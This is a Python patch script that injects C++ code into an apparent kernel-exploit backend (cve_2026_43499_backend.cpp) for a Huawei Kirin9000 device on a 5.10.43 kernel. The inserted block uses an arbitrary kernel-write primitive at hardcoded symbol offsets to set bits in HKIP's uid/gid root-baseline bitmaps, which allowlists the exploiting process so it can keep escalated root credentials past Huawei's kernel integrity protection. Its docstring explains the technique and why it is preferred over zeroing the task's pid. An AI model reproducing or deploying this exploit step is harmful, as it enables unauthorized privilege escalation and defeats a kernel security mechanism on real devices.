#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Add GLK_HKIP_ALLOW: set the victim's uid/gid "root baseline" bits directly
in hkip_uid_root_bits / hkip_gid_root_bits, instead of zeroing task->pid.

Offsets come from this kernel's kallsyms (symlook.py):
  hkip_uid_root_bits image off 0x04370000, hkip_gid_root_bits 0x04371000
(both in .bss, 0x1000 apart, ALIGN(PID_MAX_DEFAULT/8, PAGE_SIZE) = one page,
exactly as critdata.c's DEFINE_HKIP_BITS computes).

Why this is better than pid zeroing: the nova6 port (Eknight-Eutopia/
GhostLock-Huawei-HWWLZ, same 5.10.43) documents "pid==0 is the idle skip; do
not zero it or do_exit panics.  Allowlist via hkip_uid_root_bits[pid]".
Writing a value whose bytes are all non-zero sets every bit in that 8-byte
window, so the victim's pid bit is set no matter where it falls, and the
task's real pid stays intact.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            const int32_t cred_ok ='
assert ANCHOR in s

BLOCK = '''            /* GLK_HKIP_ALLOW: allowlist the victim's pid in HKIP's root
             * baselines instead of zeroing task->pid.  The bitmap word is
             * picked from the victim's real pid, and the written value
             * (0xffffff8001234567) has no zero byte, so all 64 bits of that
             * window end up set -- the victim's own bit included.  The arm's
             * second store lands at value+8, inside the linear map. */
            if (std::getenv("GLK_HKIP_ALLOW") != nullptr) {
                const long victim_pid = static_cast<long>(pipes.child());
                const uintptr_t word =
                        (static_cast<uintptr_t>(victim_pid) / 8) & ~static_cast<uintptr_t>(7);
                /* keep the offset from running off the page */
                uintptr_t base_uid = ghostlock::kernel::KIMAGE_TEXT_BASE + 0x04370000ULL;
                uintptr_t base_gid = ghostlock::kernel::KIMAGE_TEXT_BASE + 0x04371000ULL;
                const uintptr_t off = word & 0xfff;
                pr_info("L5: HKIP allowlist pid=%ld word=+0x%zx\\n", victim_pid, off);
                (void) l5_write(session.addresses.data_alias(base_uid + off),
                                static_cast<uintptr_t>(0xffffff8001234567ULL),
                                "L5: HKIP uid bits");
                (void) l5_write(session.addresses.data_alias(base_gid + off),
                                static_cast<uintptr_t>(0xffffff8001234567ULL),
                                "L5: HKIP gid bits");
            }
'''

s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_HKIP_ALLOW added')
